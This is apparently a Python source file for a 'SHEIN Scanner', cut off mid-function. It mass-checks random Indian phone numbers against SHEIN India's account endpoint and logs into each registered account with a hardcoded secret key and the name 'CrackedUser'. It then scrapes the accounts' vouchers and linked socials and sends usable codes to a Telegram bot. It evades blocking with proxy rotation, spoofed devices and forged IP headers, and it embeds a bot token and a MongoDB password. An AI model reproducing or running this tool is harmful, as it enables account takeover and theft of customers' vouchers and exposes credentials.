#!/usr/bin/env python3
"""
SHEIN Scanner - PHP Method in Python
Uses HTTP/2, TLS 1.3, and device rotation like PHP version
"""

import asyncio
import random
import requests
import aiohttp
import time
import os
import sys
import json
import re
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor
from collections import defaultdict
import urllib3
import threading

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from pymongo import MongoClient
    MONGO_AVAILABLE = True
except ImportError:
    MONGO_AVAILABLE = False
    print("[!] pymongo not installed. Run: pip install pymongo[srv]")

try:
    import httpx
    HTTP2_AVAILABLE = True
except ImportError:
    HTTP2_AVAILABLE = False
    print("[!] httpx not installed. HTTP/2 disabled. Run: pip install httpx")

# ================= CONFIGURATION =================
BATCH_SIZE = 2000
SECRET_KEY = "3LFcKwBTXcsMzO5LaUbNYoyMSpt7M3RP5dW9ifWffzg"
BASE_URL_CREATOR = "https://shein-creator-backend-151437891745.asia-south1.run.app"
BASE_URL_UAAS = "https://api.services.sheinindia.in/uaas"
BASE_URL_RIL = "https://api.services.sheinindia.in/rilfnlwebservices/v2/rilfnl"

HITS_FILE = "super_hits.txt"
PROXY_FILE = "proxy.txt"
RETRY_FILE = "retry_hits.txt"

TELEGRAM_BOT_TOKEN = "8489120158:AAEoVXgQDQ4YLbVm9qUljW-SXopRsNjaowo"
ADMIN_CHAT_ID = "8551009091"

MONGO_URI = "mongodb+srv://thakues:thakurains@thakur2.y9dlsd5.mongodb.net/"
MONGO_DB = "kittu_scanner"
MONGO_ENABLED = False
mongo_db = None

REQUEST_DELAY = 0.1
MAX_RETRIES = 3
MAX_CONCURRENT = 10   # sweet spot: proxies alive + RPM stable
PROXY_REVIVE_INTERVAL = 120  # revive dead proxies every 2 min

if os.name == 'nt':
    os.system('color')

CYAN    = '\033[96m'
GREEN   = '\033[92m'
RED     = '\033[91m'
YELLOW  = '\033[93m'
WHITE   = '\033[97m'
GREY    = '\033[90m'
RESET   = '\033[0m'
BOLD    = '\033[1m'
MAGENTA = '\033[95m'

# Proxy Globals
PROXY_LIST = []
PROXY_INDEX = 0
PROXY_ENABLED = True
PROXY_LOCK = threading.Lock()
DEAD_PROXIES = set()
PROXY_FAIL_COUNT = defaultdict(int)
PROXY_FAIL_THRESHOLD = 15  # more tolerant with few proxies
PROXY_LAST_REVIVE = 0

# ================= 29 DEVICES =================
DEVICE_BRANDS = [
    ['Samsung',  'SM-S911B',    'Samsung Galaxy S23'],
    ['Samsung',  'SM-S928B',    'Samsung Galaxy S24 Ultra'],
    ['Samsung',  'SM-A546B',    'Samsung Galaxy A54'],
    ['Samsung',  'SM-M546B',    'Samsung Galaxy M54'],
    ['Samsung',  'SM-A736B',    'Samsung Galaxy A73'],
    ['OnePlus',  'CPH2449',     'OnePlus 11'],
    ['OnePlus',  'CPH2551',     'OnePlus 12'],
    ['OnePlus',  'LE2125',      'OnePlus 9 Pro'],
    ['Google',   'Pixel 8',     'Google Pixel 8'],
    ['Google',   'Pixel 8 Pro', 'Google Pixel 8 Pro'],
    ['Google',   'Pixel 7a',    'Google Pixel 7a'],
    ['Xiaomi',   'M2012K11AG',  'Xiaomi Mi 11'],
    ['Xiaomi',   '2304FPN6DG',  'Xiaomi 13T Pro'],
    ['Xiaomi',   '23127PN0CC',  'Xiaomi 13'],
    ['Redmi',    '23049RAD8C',  'Redmi Note 12 Pro'],
    ['Redmi',    '22111317G',   'Redmi Note 11'],
    ['Vivo',     'V2120',       'Vivo X70'],
    ['Vivo',     'V2254',       'Vivo V29 Pro'],
    ['Vivo',     'V2309',       'Vivo Y200'],
    ['Oppo',     'CPH2211',     'Oppo Reno6'],
    ['Oppo',     'CPH2525',     'Oppo Reno11 Pro'],
    ['Oppo',     'CPH2413',     'Oppo A98'],
    ['Realme',   'RMX3771',     'Realme 11 Pro'],
    ['Realme',   'RMX3686',     'Realme GT Neo 5'],
    ['iQOO',     'V2254A',      'iQOO 11'],
    ['Motorola', 'XT2341-1',    'Motorola Edge 40 Pro'],
    ['Nothing',  'A065',        'Nothing Phone 2'],
    ['Poco',     'M2012K11AG',  'Poco X3 Pro'],
    ['Poco',     '22041219PG',  'Poco F4'],
]

def get_random_device():
    brand_data = random.choice(DEVICE_BRANDS)
    brand, model, full_name = brand_data
    android_ver = random.randint(12, 14)
    api_level   = random.randint(31, 34)
    build_id    = ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789', k=8))
    return {
        'user_agent':  f"SHEIN/1.0.8 (Linux; Android {android_ver}; {model} Build/{build_id})",
        'client_type': f"Android/{api_level}",
        'model': model, 'brand': brand, 'full_name': full_name
    }

def gen_ad_id():
    def r(n): return ''.join(random.choices('0123456789abcdef', k=n))
    return f"{r(8)}-{r(4)}-4{r(3)}-{random.choice('89ab')}{r(3)}-{r(12)}"

# ================= NUMBER GENERATION =================
POPULAR_PREFIXES = ["63","62","65","70","72","73","74","76","78","79",
                    "80","81","82","83","84","85","86","87","88","89",
                    "90","91","93","96","97","98","99"]
OTHER_PREFIXES   = [str(i) for i in range(60, 100) if str(i) not in POPULAR_PREFIXES]
PREFIXES_WEIGHTED = POPULAR_PREFIXES * 3 + OTHER_PREFIXES

scanned_numbers = set()
scanned_lock    = threading.Lock()
cluster_queue   = []
cluster_lock    = threading.Lock()
prefix_hits     = defaultdict(int)
prefix_total    = defaultdict(int)
prefix_lock     = threading.Lock()

# ---- Retry queue: acc check failed numbers ----
retry_queue  = []
retry_lock   = threading.Lock()

def get_hot_prefix():
    with prefix_lock:
        if not prefix_hits:
            return random.choice(PREFIXES_WEIGHTED)
        top = sorted(prefix_hits.items(), key=lambda x: x[1], reverse=True)[:10]
        if random.random() < 0.3:
            return random.choice(PREFIXES_WEIGHTED)
        return random.choice([p for p, _ in top])

def add_cluster(base_number, spread=150):
    try:
        base = int(base_number)
        with scanned_lock:
            with cluster_lock:
                existing = set(cluster_queue)
            nums = []
            for offset in range(-spread, spread + 1):
                n = str(base + offset)
                if len(n) == 10 and n != base_number and n not in scanned_numbers and n not in existing:
                    nums.append(n)
        with cluster_lock:
            cluster_queue.extend(nums)
    except:
        pass

def gen_random_numbers(count):
    nums = []
    with scanned_lock:
        attempts = 0
        while len(nums) < count and attempts < count * 2:
            attempts += 1
            pfx = random.choice(PREFIXES_WEIGHTED)
            num = pfx + ''.join(random.choices('0123456789', k=8))
            if num not in scanned_numbers:
                nums.append(num)
    return nums

def gen_sequential_block(count):
    pfx = get_hot_prefix()
    remaining = 10 - len(pfx)
    max_val = 10 ** remaining
    start = random.randint(0, max(max_val - count, 1))
    nums = []
    with scanned_lock:
        for i in range(count):
            num = pfx + str(start + i).zfill(remaining)
            if num not in scanned_numbers and len(num) == 10:
                nums.append(num)
    return nums, pfx

def gen_cluster_numbers(count):
    with cluster_lock:
        raw = cluster_queue[:count]
        del cluster_queue[:count]
    with scanned_lock:
        return [n for n in raw if n not in scanned_numbers]

def get_smart_batch(batch_size):
    with cluster_lock:
        cq = len(cluster_queue)
    if cq > 0:
        nums = gen_cluster_numbers(batch_size)
        if nums:
            with scanned_lock:
                scanned_numbers.update(nums)
            return nums, f"🎯 CLUSTER ({cq} queued)"

    random_count = int(batch_size * 0.6)
    seq_count    = batch_size - random_count
    random_nums  = gen_random_numbers(random_count)
    seq_nums, pfx = gen_sequential_block(seq_count)

    all_nums = random_nums + seq_nums
    random.shuffle(all_nums)
    with scanned_lock:
        all_nums = list(dict.fromkeys(n for n in all_nums if n not in scanned_numbers))
        scanned_numbers.update(all_nums)

    return all_nums, f"📱 MIX (R:{len(random_nums)} + S:{len(seq_nums)} [{pfx}XX])"

# ================= PROXY HELPERS =================
def load_proxies():
    global PROXY_LIST, PROXY_ENABLED
    if not os.path.exists(PROXY_FILE):
        print(f"{YELLOW}[!] proxy.txt not found. Running without proxies.{RESET}")
        PROXY_ENABLED = False
        return
    try:
        with open(PROXY_FILE, 'r') as f:
            raw = [l.strip() for l in f if l.strip()]
        valid = []
        for p in raw:
            p = p.rstrip(':')
            if p.startswith(('http://', 'https://')):   valid.append(p)
            elif re.match(r'^\d+\.\d+\.\d+\.\d+:\d+$', p): valid.append(f"http://{p}")
            elif ':' in p and '@' in p:                 valid.append(f"http://{p}")
            elif ':' in p:                              valid.append(f"http://{p}")
        PROXY_LIST = valid
        if PROXY_LIST:
            print(f"{GREEN}[+] Loaded {len(PROXY_LIST)} proxies{RESET}")
            PROXY_ENABLED = True
        else:
            print(f"{YELLOW}[!] No valid proxies.{RESET}")
            PROXY_ENABLED = False
    except Exception as e:
        print(f"{RED}[!] Proxy load error: {e}{RESET}")
        PROXY_ENABLED = False

def revive_proxies():
    """Periodically un-dead all proxies so they get another chance"""
    global PROXY_LAST_REVIVE
    now = time.time()
    if now - PROXY_LAST_REVIVE > PROXY_REVIVE_INTERVAL:
        with PROXY_LOCK:
            count = len(DEAD_PROXIES)
            DEAD_PROXIES.clear()
            for k in list(PROXY_FAIL_COUNT.keys()):
                PROXY_FAIL_COUNT[k] = 0
        if count:
            print(f"\n{GREEN}[+] Proxy revive: {count} proxies un-dead{RESET}")
        PROXY_LAST_REVIVE = now

def get_next_proxy():
    global PROXY_INDEX
    if not PROXY_ENABLED or not PROXY_LIST:
        return None
    revive_proxies()
    with PROXY_LOCK:
        for _ in range(min(200, len(PROXY_LIST))):
            proxy = PROXY_LIST[PROXY_INDEX]
            PROXY_INDEX = (PROXY_INDEX + 1) % len(PROXY_LIST)
            if proxy not in DEAD_PROXIES:
                return proxy
    return random.choice(PROXY_LIST)

def get_proxy_dict():
    """get_next_proxy() se requests-style dict banao — hit_retry_worker ke liye"""
    px = get_next_proxy()
    if not px:
        return None
    return {"http": px, "https": px}

def mark_proxy_dead(proxy_url):
    if not proxy_url: return
    with PROXY_LOCK:
        PROXY_FAIL_COUNT[proxy_url] += 1
        if PROXY_FAIL_COUNT[proxy_url] >= PROXY_FAIL_THRESHOLD:
            DEAD_PROXIES.add(proxy_url)

def get_aiohttp_proxy():
    return get_next_proxy()

# ================= TELEGRAM (always direct) =================
def send_telegram_alert(message):
    if not TELEGRAM_BOT_TOKEN or not ADMIN_CHAT_ID:
        return
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    for _ in range(3):
        try:
            r = requests.post(url, json={
                "chat_id": ADMIN_CHAT_ID,
                "text": message,
                "parse_mode": "Markdown"
            }, timeout=15, proxies=None, verify=False)
            if r.status_code == 200: return
            elif r.status_code == 429: time.sleep(3)
        except Exception:
            time.sleep(1)

# ================= ACCOUNT CHECK (shared utility) =================
ACCOUNT_URL  = "https://www.sheinindia.in/api/auth/accountCheck"
CHECK_TIMEOUT = aiohttp.ClientTimeout(total=12, connect=5)

async def do_account_check(session, guest_token, phone, proxy_url=None):
    """
    Returns (phone, enc_id) on hit, None on miss, raises on error.
    proxy_url=None  → direct connection
    proxy_url=str   → via proxy
    """
    device = get_random_device()
    fwd_ip = f"{random.randint(49,150)}.{random.randint(10,255)}.{random.randint(10,255)}.{random.randint(1,255)}"
    headers = {
        "Host": "www.sheinindia.in",
        "Authorization": f"Bearer {guest_token}",
        "User-Agent": device['user_agent'],
        "Client_type": device['client_type'],
        "Ad_id": gen_ad_id(),
        "X-Tenant": "B2C",
        "X-Tenant-Id": "SHEIN",
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept": "application/json, text/plain, */*",
        "Accept-Encoding": "gzip, deflate, br",
        "Accept-Language": "en-IN,en-GB;q=0.9,en-US;q=0.8",
        "X-Requested-With": "XMLHttpRequest",
        "X-Forwarded-For": fwd_ip,
        "Origin": "https://www.sheinindia.in",
        "Referer": "https://www.sheinindia.in/",
        "Connection": "keep-alive",
        "Sec-Fetch-Dest": "empty",
        "Sec-Fetch-Mode": "cors",
        "Sec-Fetch-Site": "same-origin",
    }
    async with session.post(
        ACCOUNT_URL,
        data=f"mobileNumber={phone}",
        headers=headers,
        timeout=CHECK_TIMEOUT,
        ssl=False,
        proxy=proxy_url
    ) as resp:
        if resp.status == 200:
            j = json.loads(await resp.text())
            if j.get('success') is True and j.get('encryptedId'):
                return (phone, j['encryptedId'])
            return None   # registered=False, valid response
        elif resp.status == 429:
            raise aiohttp.ClientResponseError(
                resp.request_info, resp.history, status=429)
        elif resp.status == 403:
            raise aiohttp.ClientResponseError(
                resp.request_info, resp.history, status=403)
        else:
            raise aiohttp.ClientResponseError(
                resp.request_info, resp.history, status=resp.status)

# ================= SHEIN ENGINE =================
class SheinEngine:
    def __init__(self):
        self.session  = requests.Session()
        self.executor = ThreadPoolExecutor(max_workers=30)

        self.total_scans    = 0
        self.total_hits     = 0
        self.total_vouchers = 0
        self.total_filtered = 0
        self.total_errors   = 0
        self.tg_sent        = 0
        self.login_fails    = 0
        self.scrape_fails   = 0
        self.retry_hits     = 0   # hits found by retry worker
        self.retry_queue_sz = 0   # snapshot for display
        self.start_time     = time.time()
        self.pause_until    = 0
        self.batch_num      = 0
        self.current_mode   = ""
        self.retry_token    = None          # token shared by retry worker
        self.retry_token_ts = 0

        # HIT retry queue — login/scrape fail hue confirmed hits
        self.hit_retry_pending = []         # list of (phone, enc_id)
        self.hit_retry_lock    = threading.Lock()
        self.hit_retry_count   = 0          # total retried hits

        self.init_mongodb()

        if HTTP2_AVAILABLE:
            self.http2_client = httpx.Client(http2=True, verify=False)
            print(f"{GREEN}[+] HTTP/2 enabled{RESET}")
        else:
            self.http2_client = None
            print(f"{YELLOW}[!] HTTP/2 disabled{RESET}")

    def init_mongodb(self):
        global MONGO_ENABLED, mongo_db
        if not MONGO_AVAILABLE: return
        try:
            client = MongoClient(MONGO_URI, serverSelectionTimeoutMS=5000)
            client.admin.command('ping')
            mongo_db = client[MONGO_DB]
            MONGO_ENABLED = True
            print(f"{GREEN}[+] MongoDB connected!{RESET}")
        except:
            print(f"{RED}[!] MongoDB connection failed{RESET}")
            MONGO_ENABLED = False

    def rand_ip(self):
        return f"{random.randint(49,150)}.{random.randint(10,255)}.{random.randint(10,255)}.{random.randint(1,255)}"

    def get_guest_token(self):
        url = f"{BASE_URL_UAAS}/jwt/token/client"
        for attempt in range(1, 8):
            try:
                device = get_random_device()
                headers = {
                    "User-Agent": device['user_agent'],
                    "Client_type": device['client_type'],
                    "X-Tenant-Id": "SHEIN",
                    "X-Tenant": "B2C",
                    "Ad_id": gen_ad_id(),
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Accept": "application/json",
                    "Accept-Encoding": "gzip, deflate",
                }
                data = "grantType=client_credentials&clientName=trusted_client&clientSecret=secret"

                if HTTP2_AVAILABLE and self.http2_client:
                    try:
                        resp = self.http2_client.post(url, data=data, headers=headers, timeout=15)
                        if resp.status_code == 200:
                            token = resp.json().get('access_token')
                            if token:
                                print(f"{GREEN}[✓] Token HTTP/2 (attempt {attempt}) - {device['brand']} {device['model']}{RESET}")
                                return token
                    except: pass

                fresh = requests.Session()
                resp  = fresh.post(url, data=data, headers=headers, timeout=15, proxies=None, verify=False)
                fresh.close()
                if resp.status_code == 200:
                    token = resp.json().get('access_token')
                    if token:
                        print(f"{GREEN}[✓] Token HTTP/1.1 (attempt {attempt}) - {device['brand']} {device['model']}{RESET}")
                        return token
                elif resp.status_code == 403:
                    print(f"{YELLOW}[⚠] 403 token (attempt {attempt}/7) switching device...{RESET}")
                    time.sleep(2)
                else:
                    time.sleep(1)
            except Exception as e:
                print(f"{YELLOW}[⚠] Token error (attempt {attempt}/7): {str(e)[:50]}{RESET}")
                time.sleep(1)
        return None

    # ---- MAIN SCANNER batch ----
    async def mass_scan_batch(self, session, guest_token, numbers):
        hits = []
        sem  = asyncio.Semaphore(MAX_CONCURRENT)

        async def check_number(phone):
            async with sem:
                await asyncio.sleep(REQUEST_DELAY * random.uniform(0.5, 1.5))
                # Scan uses proxy (WAF bypass); login/scrape use direct
                px = get_aiohttp_proxy() if PROXY_ENABLED else None
                try:
                    result = await do_account_check(session, guest_token, phone, proxy_url=px)
                    self.total_scans += 1
                    with scanned_lock:
                        scanned_numbers.add(phone)
                    with prefix_lock:
                        prefix_total[phone[:2]] += 1
                    if result:
                        with prefix_lock:
                            prefix_hits[phone[:2]] += 1
                    return result

                except asyncio.TimeoutError:
                    mark_proxy_dead(px)
                    self.total_errors += 1
                    with retry_lock:
                        retry_queue.append(phone)
                    return None

                except aiohttp.ClientConnectorError:
                    mark_proxy_dead(px)
                    self.total_errors += 1
                    with retry_lock:
                        retry_queue.append(phone)
                    return None

                except aiohttp.ClientResponseError as e:
                    if e.status == 429:
                        self.total_errors += 1
                        with retry_lock:
                            retry_queue.append(phone)
                    elif e.status == 403:
                        self.total_errors += 1
                        with retry_lock:
                            retry_queue.append(phone)
                    else:
                        self.total_errors += 1
                    return None

                except Exception:
                    self.total_errors += 1
                    return None

        results = await asyncio.gather(*[check_number(p) for p in numbers], return_exceptions=True)
        for r in results:
            if r and isinstance(r, tuple):
                hits.append(r)
        return hits

    def login(self, phone, enc_id, proxy_dict=None):
        url = f"{BASE_URL_CREATOR}/api/v1/auth/generate-token"
        device = get_random_device()
        headers = {
            "User-Agent":     device['user_agent'],
            "Client_type":    device['client_type'],
            "Client_version": "1.0.8",
            "X-Tenant-Id":    "SHEIN",
            "X-Tenant":       "B2C",
            "Ad_id":          gen_ad_id(),
            "Content-Type":   "application/json",
            "Accept":         "application/json",
            "Accept-Encoding":"gzip, deflate",
            "X-Forwarded-For": self.rand_ip(),
        }
        payload = {
            "client_type":    device['client_type'],
            "phone_number":   phone,
            "secret_key":     SECRET_KEY,
            "user_id":        enc_id,
            "user_name":      "CrackedUser",
            "gender":         "FEMALE",
            "client_version": "1.0.8"
        }
        for attempt in range(5):
            try:
                resp = self.session.post(url, json=payload, headers=headers,
                                         timeout=25, proxies=proxy_dict, verify=False)
                if resp.status_code in [200, 201]:
                    token = resp.json().get('access_token')
                    if token: return token
                elif resp.status_code == 429:
                    time.sleep(3); continue
                elif resp.status_code == 503:
                    time.sleep(2); continue
                else:
                    print(f"{YELLOW}  [login] HTTP {resp.status_code}: {resp.text[:60]}{RESET}")
                    time.sleep(1)
            except Exception as e:
                print(f"{YELLOW}  [login] attempt {attempt+1} error: {str(e)[:50]}{RESET}")
                time.sleep(1)
        return None

    def scrape(self, token, enc_id, phone=""):
        results = {"socials": "Not Linked", "coupons": []}
        device  = get_random_device()
        hdrs    = {
            "Authorization":  f"Bearer {token}",
            "User-Agent":     device['user_agent'],
            "Client_type":    device['client_type'],
            "Client_version": "1.0.8",
            "X-Tenant-Id":    "SHEIN",
            "X-Tenant":       "B2C",
            "Ad_id":          gen_ad_id(),
            "Accept":         "application/json",
            "Accept-Encoding":"gzip, deflate",
            "X-Forwarded-For": self.rand_ip(),
        }
        try:
            r = self.session.get(f"{BASE_URL_RIL}/users/{enc_id}/couponbonanza?fields=FULL",
                                 headers=hdrs, timeout=15, proxies=None, verify=False)
            if r.status_code == 200:
                for c in r.json().get('coupons', []):
                    results['coupons'].append({
                        'code': c.get('code'), 'amt': c.get('value'),
                        'exp': c.get('expiry_date'),
                        'min_purchase': c.get('min_purchase_amount', 9999)
                    })
        except Exception as e:
            print(f"{YELLOW}  [bonanza] {str(e)[:50]}{RESET}")

        try:
            r = self.session.get(f"{BASE_URL_CREATOR}/api/v1/user",
                                 headers=hdrs, timeout=15, proxies=None, verify=False)
            if r.ok:
                j = r.json()
                v = j.get('user_data', {}).get('vouchers', [])
                vd = j.get('user_data', {}).get('voucher_data')
                if vd: v.append(vd)
                for i in v:
                    if i.get('voucher_code'):
                        results['coupons'].append({
                            'code': i.get('voucher_code'), 'amt': i.get('voucher_amount'),
                            'exp': i.get('expiry_date'),
                            'min_purchase': i.get('min_purchase_amount', 9999)
                        })
        except Exception as e:
            print(f"{YELLOW}  [creator] {str(e)[:50]}{RESET}")

        try:
            r = self.session.get(f"{BASE_URL_RIL}/users/current",
                                 headers=hdrs, timeout=10, proxies=None, verify=False)
            if r.ok:
                d = r.json()
                if d.get('socialLoginList'):
                    results['socials'] = f"LINKED: {d['socialLoginList']}"
        except: pass

        print(f"{CYAN}  [scrape] {phone} → {len(results['coupons'])} coupon(s){RESET}")
        return results

    def crack_hit(self, phone, enc_id, label="SCAN"):
        print(f"{WHITE}  [crack/{label}] Logging in {phone}...{RESET}")
        token = self.login(phone, enc_id)
        if not token:
            self.login_fails += 1
            print(f"{RED}  [crack/{label}] LOGIN FAILED {phone} — queued for retry{RESET}")
            # File mein bhi save (backup)
            try:
                with open(RETRY_FILE, "a") as f:
                    f.write(f"{phone}|{enc_id}|{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
            except: pass
            # Hit retry queue mein daalo — automatically retry hoga
            if label != "HIT-RETRY":  # infinite loop avoid karo
                with self.hit_retry_lock:
                    self.hit_retry_pending.append((phone, enc_id))
            return None
        data = self.scrape(token, enc_id, phone)
        if not data or not data.get('coupons'):
            self.scrape_fails += 1
        return data

    def process_hit(self, phone, enc_id, source, engine):
        """Login + scrape + filter + TG + save. Called from both scan & retry worker."""
        data = self.crack_hit(phone, enc_id, label=source)
        if not data or not data.get('coupons'):
            return

        seen   = set()
        unique = []
        for c in data['coupons']:
            code = c.get('code')
            if code and code not in seen:
                seen.add(code)
                unique.append(c)
        data['coupons'] = unique
        engine.total_vouchers += len(unique)

        filtered = []
        for c in data['coupons']:
            exp   = str(c.get('exp', ''))
            min_p = int(c.get('min_purchase', 9999))
            if '01-31' in exp:
                print(f"{YELLOW}  [SKIP] {c.get('code')} — Jan31{RESET}")
                continue
            if min_p != 0:
                print(f"{YELLOW}  [SKIP] {c.get('code')} — min₹{min_p}{RESET}")
                continue
            filtered.append(c)
            self.save_voucher_to_mongo(phone, c)

        self.save_hit(phone, data)

        if filtered:
            engine.total_filtered += len(filtered)
            tg = f"*🔥 HIT: {phone}* [{source}]\n"
            tg += f"Socials: `{data['socials']}`\n"
            tg += f"Vouchers: `{len(filtered)}`\n"
            for c in filtered:
                tg += f"🎟 `{c.get('code')}` (₹{c.get('amt')})\nExp: {c.get('exp','N/A')}\n"
            send_telegram_alert(tg)
            engine.tg_sent += len(filtered)
            print(f"{GREEN}  [✓] TG sent! {len(filtered)} vouchers{RESET}")
        else:
            print(f"{YELLOW}  [—] No vouchers passed filter{RESET}")

    def save_hit(self, phone, data):
        if not data.get('coupons'): return
        try:
            with open(HITS_FILE, "a", encoding="utf-8") as f:
                t = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                line = f"[{t}] {phone} | {data['socials']} | Coupons: {len(data['coupons'])}\n"
                for c in data['coupons']:
                    line += f"    -> {c['code']} (₹{c['amt']}) exp:{c.get('exp','?')} min:₹{c.get('min_purchase','?')}\n"
                line += "-"*50 + "\n"
                f.write(line)
        except: pass
        if MONGO_ENABLED and mongo_db is not None:
            try:
                mongo_db.hits.insert_one({
                    "phone": phone, "socials": data.get('socials','N/A'),
                    "coupons": data.get('coupons',[]),
                    "coupon_count": len(data.get('coupons',[])),
                    "timestamp": datetime.now(), "source": "kittu_scanner_php"
                })
            except: pass

    def save_voucher_to_mongo(self, phone, voucher):
        if MONGO_ENABLED and mongo_db is not None:
            try:
                mongo_db.vouchers.update_one(
                    {"code": voucher.get('code')},
                    {"$set": {
                        "phone": phone, "code": voucher.get('code'),
                        "amount": voucher.get('amt'), "expiry": voucher.get('exp'),
                        "min_purchase": voucher.get('min_purchase', 0),
                        "timestamp": datetime.now(), "source": "kittu_scanner_php"
                    }}, upsert=True
                )
            except: pass

# ================= HIT RETRY WORKER =================
async def hit_retry_worker(engine: SheinEngine):
    """
    Confirmed hit mila (registered number) par login/scrape fail hua —
    exact same 3-phase system:
      Phase 1: 5x DIRECT login (2s,4s,6s,8s,10s delay)
      Phase 2: 3x PROXY login
      Phase 3: 1x DIRECT final
      Phir bhi fail → wapas queue — kabhi nahi chhodata
    """
    print(f"{MAGENTA}[HIT-RETRY] Worker started — 3-phase hit retry active{RESET}")

    def try_login_scrape(phone, enc_id, proxy_dict=None):
        """Sync: login + scrape. proxy_dict = {'http':..,'https':..} or None"""
        token = engine.login(phone, enc_id, proxy_dict=proxy_dict)
        if not token:
            return None          # login fail
        data = engine.scrape(token, enc_id, phone)
        return data              # None or dict with coupons

    async def run_attempt(phone, enc_id, proxy_dict=None):
        try:
            return await asyncio.get_event_loop().run_in_executor(
                engine.executor,
                lambda: try_login_scrape(phone, enc_id, proxy_dict)
            )
        except Exception:
            return None

    def finish_hit(phone, data):
        """Voucher filter + save + TG"""
        seen, unique = set(), []
        for c in data['coupons']:
            code = c.get('code')
            if code and code not in seen:
                seen.add(code); unique.append(c)
        data['coupons'] = unique
        engine.total_vouchers += len(unique)

        filtered = []
        for c in unique:
            exp   = str(c.get('exp', ''))
            min_p = int(c.get('min_purchase', 9999))
            if '01-31' in exp: continue
            if min_p != 0:     continue
            filtered.append(c)
            engine.save_voucher_to_mongo(phone, c)

        engine.save_hit(phone, data)

        if filtered:
            engine.total_filtered += len(filtered)
            tg_msg  = f"*🔄 HIT-RETRY: {phone}*\n"
            tg_msg += f"Vouchers: `{len(filtered)}`\n"
            for c in filtered:
                tg_msg += f"🎟 `{c.get('code')}` (₹{c.get('amt')})\n"
                tg_msg += f"Exp: {c.get('exp','N/A')}\n"
            send_telegram_alert(tg_msg)
            engine.tg_sent += len(filtered)
            print(f"{GREEN}  [HIT-RETRY] TG sent! {len(filtered)} vouchers{RESET}")

    while True:
        await asyncio.sleep(5)

        with engine.hit_retry_lock:
            if not engine.hit_retry_pending:
                continue
            phone, enc_id = engine.hit_retry_pending.pop(0)

        print(f"\n{MAGENTA}[HIT-RETRY] {phone} → Phase1 (5x direct)...{RESET}")
        result = None

        # ── Phase 1: 5× DIRECT ──────────────────────────────
        for i in range(1, 6):
            result = await run_attempt(phone, enc_id, proxy_dict=None)
            if result is not None:
                break
            await asyncio.sleep(i * 2)   # 2,4,6,8,10s

        # ── Phase 2: 3× PROXY ───────────────────────────────
        if result is None:
            print(f"{YELLOW}  [HIT-RETRY] {phone} → Phase2 (3x proxy)...{RESET}")
            for i in range(1, 4):
                px = get_proxy_dict()    # requests-style dict
                result = await run_attempt(phone, enc_id, proxy_dict=px)
                if result is not None:
                    break
                await asyncio.sleep(5)

        # ── Phase 3: 1× DIRECT final ────────────────────────
        if result is None:
            print(f"{YELLOW}  [HIT-RETRY] {phone} → Phase3 (final direct)...{RESET}")
            result = await run_attempt(phone, enc_id, proxy_dict=None)

        # ── Still fail → wapas queue ────────────────────────
        if result is None:
            print(f"{RED}  [HIT-RETRY] {phone} ALL phases failed → back to queue{RESET}")
            with engine.hit_retry_lock:
                engine.hit_retry_pending.append((phone, enc_id))
            await asyncio.sleep(60)   # 1 min baad dobara
            continue

        # ── Hit mila ✅ ─────────────────────────────────────
        engine.hit_retry_count += 1
        engine.total_hits += 1
        add_cluster(phone, spread=150)
        print(f"\n{GREEN}[HIT-RETRY] SUCCESS: {phone}{RESET}")
        await asyncio.get_event_loop().run_in_executor(
            engine.executor,
            lambda p=phone, d=result: finish_hit(p, d)
        )

# ================= BACKGROUND RETRY WORKER =================
async def retry_worker(engine: SheinEngine, session: aiohttp.ClientSession):
    """
    Alag background loop — main scanner ke saath parallel chalta hai.
    Har failed number ke liye (concurrently):
      Phase 1: 5x DIRECT + delay (2s,4s,6s,8s,10s)
      Phase 2: 3x PROXY se
      Phase 3: 1x DIRECT final
      Phir bhi fail → wapas retry_queue — kabhi nahi chhodata
    """
    print(f"{CYAN}[RETRY-WORKER] Started — parallel background retry active{RESET}")

    RETRY_SEM = asyncio.Semaphore(30)  # 30 numbers concurrently

    async def process_found(phone_r, enc_id, label):
        engine.retry_hits += 1
        engine.total_hits += 1
        add_cluster(phone_r, spread=150)
        print(f"\n{MAGENTA}[RETRY-HIT] {phone_r} [{label}]{RESET}")
        await asyncio.get_event_loop().run_in_executor(
            engine.executor,
            lambda p=phone_r, e=enc_id, l=label: engine.process_hit(p, e, l, engine)
        )

    async def retry_single(phone, token):
        async with RETRY_SEM:

            # ---- Phase 1: 5x DIRECT with increasing delay ----
            for attempt in range(1, 6):
                await asyncio.sleep(attempt * 2)  # 2,4,6,8,10s
                try:
                    result = await do_account_check(session, token, phone, proxy_url=None)
                    # Got a real answer (hit or not registered) → stop retrying
                    if result:
                        await process_found(result[0], result[1], f"RETRY-D{attempt}")
                    return  # definitive answer — don't retry further
                except asyncio.TimeoutError:
                    continue
                except aiohttp.ClientResponseError:
                    continue
                except Exception:
                    continue

            # ---- Phase 2: 3x PROXY ----
            for attempt in range(1, 4):
                await asyncio.sleep(2)
                px = get_aiohttp_proxy() if PROXY_ENABLED else None
                try:
                    result = await do_account_check(session, token, phone, proxy_url=px)
                    if result:
                        await process_found(result[0], result[1], f"RETRY-P{attempt}")
                    return  # definitive
                except asyncio.TimeoutError:
                    if px: mark_proxy_dead(px)
                    continue
                except aiohttp.ClientResponseError as e:
                    if px: mark_proxy_dead(px)
                    if e.status == 429: await asyncio.sleep(5)
                    continue
                except Exception:
                    if px: mark_proxy_dead(px)
                    continue

            # ---- Phase 3: 1x DIRECT final ----
            await asyncio.sleep(3)
            try:
                result = await do_account_check(session, token, phone, proxy_url=None)
                if result:
                    await process_found(result[0], result[1], "RETRY-FINAL")
                return  # definitive
            except Exception:
                pass

            # Sab fail → wapas queue mein (kabhi nahi chhodata)
            with retry_lock:
                retry_queue.append(phone)

    while True:
        with retry_lock:
            rq_size = len(retry_queue)

        if rq_size == 0:
            await asyncio.sleep(3)
            continue

        # Token lo (har 4 min refresh)
        token = await asyncio.get_event_loop().run_in_executor(
            engine.executor, engine.get_guest_token
        )
        if not token:
            await asyncio.sleep(10)
            continue

        # Batch lo
        with retry_lock:
            batch = retry_queue[:60]
            del retry_queue[:60]

        # Sab numbers concurrently retry karo
